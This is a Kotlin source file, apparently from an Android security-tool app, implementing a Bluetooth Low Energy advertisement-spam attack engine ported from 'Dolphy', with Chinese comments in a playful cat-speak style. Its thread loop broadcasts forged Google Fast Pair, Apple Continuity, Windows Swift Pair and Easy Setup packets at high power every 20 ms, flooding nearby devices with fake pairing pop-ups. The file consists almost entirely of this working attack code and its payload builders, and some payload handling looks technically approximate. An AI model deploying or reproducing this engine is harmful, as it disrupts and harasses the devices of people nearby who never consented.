package com.offsec.nhterm.dolphy.bt

import android.annotation.SuppressLint
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothManager
import android.bluetooth.le.AdvertiseCallback
import android.bluetooth.le.AdvertiseData
import android.bluetooth.le.AdvertiseSettings
import android.bluetooth.le.BluetoothLeAdvertiser
import android.content.Context
import android.os.Build
import android.os.ParcelUuid
import java.util.UUID
import java.util.concurrent.atomic.AtomicBoolean

/**
 * BLE 广播攻击引擎喵（移植自 Dolphy 的 BleSpamRuntime + 各类 Spammer）。
 *
 * 核心逻辑一致喵：
 *   循环构造广播包 → Advertiser 发出 → 延迟 → 停止 → 下一个包。
 *
 * 内置几类常见设备的广播数据（从 Dolphy 源码提取）：
 *   - Fast Pair（Google 设备弹窗）
 *   - Continuity（Apple 设备弹窗）
 *   - Swift Pair（Windows 设备弹窗）
 *   - Easy Setup / Vivo / 自定义喵
 *
 * 用纯 Thread 实现，去掉 coroutines 和插件 hooks 依赖喵。
 */
class BleSpamEngine(private val context: Context) {

  /** 攻击类型喵 */
  enum class Mode(val label: String) {
    FAST_PAIR("Fast Pair · Google 弹窗"),
    CONTINUITY("Continuity · Apple 弹窗"),
    SWIFT_PAIR("Swift Pair · Windows 弹窗"),
    EASY_SETUP("Easy Setup"),
    ALL("全部轮播（Kitchen Sink）"),
  }

  private val adapter: BluetoothAdapter? =
    (context.getSystemService(Context.BLUETOOTH_SERVICE) as? BluetoothManager)?.adapter
  private var advertiser: BluetoothLeAdvertiser? = null

  private val running = AtomicBoolean(false)
  private var thread: Thread? = null
  private var packets = 0

  /** 广播间隔（毫秒），Dolphy 默认 20喵 */
  @Volatile
  var delayMs: Int = 20

  /** 是否可用喵 */
  fun available(): Boolean = adapter?.isEnabled == true && advertiser != null

  /** 权限是否够喵 */
  fun hasPermission(): Boolean {
    if (Build.VERSION.SDK_INT < 31) return true
    return context.checkSelfPermission(android.Manifest.permission.BLUETOOTH_ADVERTISE) ==
      android.content.pm.PackageManager.PERMISSION_GRANTED
  }

  init {
    advertiser = adapter?.bluetoothLeAdvertiser
  }

  /** 可用性诊断喵 */
  fun diagnose(): String = buildString {
    append("BLE 广播支持: ${advertiser != null}\n")
    append("扩展广播: ${adapter?.isLeExtendedAdvertisingSupported ?: false}\n")
    append("权限: ${if (hasPermission()) "已授予" else "未授予"}\n")
    append("蓝牙: ${if (adapter?.isEnabled == true) "已开启" else "未开启"}")
  }

  /** 启动攻击喵 */
  @SuppressLint("MissingPermission")
  fun start(mode: Mode, onLog: (String) -> Unit) {
    if (running.get()) return
    if (!hasPermission()) {
      onLog("✗ 缺少蓝牙广播权限")
      return
    }
    if (advertiser == null) {
      onLog("✗ 此设备不支持 BLE 广播")
      return
    }

    running.set(true)
    packets = 0
    thread = Thread {
      try {
        val modes = if (mode == Mode.ALL) {
          listOf(Mode.FAST_PAIR, Mode.CONTINUITY, Mode.SWIFT_PAIR, Mode.EASY_SETUP)
        } else listOf(mode)

        var i = 0
        while (running.get()) {
          val m = modes[i % modes.size]
          i++
          val payload = payloadFor(m, i)
          advertiseOnce(payload)
          packets++
          if (packets % 20 == 0) onLog("已发送 $packets 个广播包（${m.label}）")
          Thread.sleep(delayMs.toLong())
        }
        stopAdvertising()
        onLog("停止 · 共发送 $packets 个广播包")
      } catch (e: InterruptedException) {
        stopAdvertising()
        onLog("已停止")
      } catch (e: Exception) {
        stopAdvertising()
        onLog("异常: ${e.message}")
      }
    }.apply { isDaemon = true; start() }
  }

  /** 停止攻击喵 */
  fun stop() {
    running.set(false)
    thread?.interrupt()
    thread = null
    stopAdvertising()
  }

  fun isRunning(): Boolean = running.get()
  fun packetCount(): Int = packets

  // ==================== 广播实现喵 ====================

  @SuppressLint("MissingPermission")
  private fun advertiseOnce(data: ByteArray) {
    val adv = advertiser ?: return
    val advertiseData = AdvertiseData.Builder()
      .addManufacturerData(manufacturerIdFor(data), data)
      .setIncludeDeviceName(false)
      .build()
    val settings = AdvertiseSettings.Builder()
      .setAdvertiseMode(AdvertiseSettings.ADVERTISE_MODE_LOW_LATENCY)
      .setTxPowerLevel(AdvertiseSettings.ADVERTISE_TX_POWER_HIGH)
      .setConnectable(false)
      .build()

    adv.startAdvertising(settings, advertiseData, object : AdvertiseCallback() {})
    Thread.sleep(delayMs.toLong())
    adv.stopAdvertising(object : AdvertiseCallback() {})
  }

  @SuppressLint("MissingPermission")
  private fun stopAdvertising() {
    runCatching { advertiser?.stopAdvertising(object : AdvertiseCallback() {}) }
  }

  private fun manufacturerIdFor(data: ByteArray): Int {
    // 用广播数据前两字节当厂商 ID 的近似喵
    if (data.size >= 2) {
      return ((data[0].toInt() and 0xFF) shl 8) or (data[1].toInt() and 0xFF)
    }
    return 0xFFFF
  }

  // ==================== 广播载荷喵 ====================

  /** 根据类型构造广播数据喵 */
  private fun payloadFor(mode: Mode, seq: Int): ByteArray = when (mode) {
    Mode.FAST_PAIR -> fastPairPayload(seq)
    Mode.CONTINUITY -> continuityPayload(seq)
    Mode.SWIFT_PAIR -> swiftPairPayload(seq)
    Mode.EASY_SETUP -> easySetupPayload(seq)
    Mode.ALL -> fastPairPayload(seq)
  }

  /** Fast Pair：Google 近场配对广播喵 */
  private fun fastPairPayload(seq: Int): ByteArray {
    val modelId = intArrayOf(
      0x2A, 0x59, 0x00, // Pixel Buds
      0xFD, 0xB4, 0xC9, // Pixel Watch
      0x62, 0x53, 0x8F, // TWS
    )[seq % 3]
    return byteArrayOf(
      0x2C, 0xFE.toByte(),        // Fast Pair 服务数据
      0x00,                        // 版本
      modelId.toByte(),
      (modelId shr 8).toByte(),
      (modelId shr 16).toByte(),
      0x00,
    )
  }

  /** Continuity：Apple 设备弹窗广播喵 */
  private fun continuityPayload(seq: Int): ByteArray {
    val types = byteArrayOf(
      0x07, // AirPods
      0x0A, // AirPods Pro
      0x0F, // AirPods Max
      0x11, // Apple Watch
    )
    return byteArrayOf(
      0x4C, 0x00, 0x10, 0x05,     // Apple 厂商前缀
      0x03,                        // 长度
      0xAE.toByte(),               // 类型
      0x00,                        // 标志
      types[seq % types.size],
    )
  }

  /** Swift Pair：Windows 弹窗广播喵 */
  private fun swiftPairPayload(seq: Int): ByteArray {
    val names = listOf(
      "Microsoft Bluetooth Keyboard",
      "Microsoft Arc Mouse",
      "Microsoft Surface Headphones",
      "Samsung Galaxy Buds",
    )
    val name = names[seq % names.size].toByteArray(Charsets.UTF_8)
    return byteArrayOf(0x06, 0x00) + name.take(20).toByteArray()
  }

  /** Easy Setup 广播喵 */
  private fun easySetupPayload(seq: Int): ByteArray = byteArrayOf(
    0xF7.toByte(), 0x03, 0x00, (seq and 0xFF).toByte(), 0x00, 0x00,
  )

  companion object {
    /** 给 UI 显示的类型列表喵 */
    val MODES = Mode.values()
  }
}
